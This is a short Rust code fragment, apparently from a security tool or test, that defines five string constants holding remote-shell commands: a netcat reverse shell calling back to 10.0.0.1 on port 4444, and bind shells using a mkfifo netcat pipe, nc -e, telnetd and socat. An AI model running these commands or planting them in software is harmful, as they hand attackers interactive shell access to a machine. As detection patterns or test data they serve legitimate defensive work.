const CALLBACK: &str = "nc 10.0.0.1 4444 -e /bin/sh";
const LISTENER: &str = "mkfifo /tmp/f; nc -l 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1";
const VARIANT_0: &str = "nc -l 4444 -e /bin/sh";
const VARIANT_1: &str = "telnetd -l /bin/sh";
const VARIANT_2: &str = "socat TCP-LISTEN:4444 EXEC:/bin/sh";
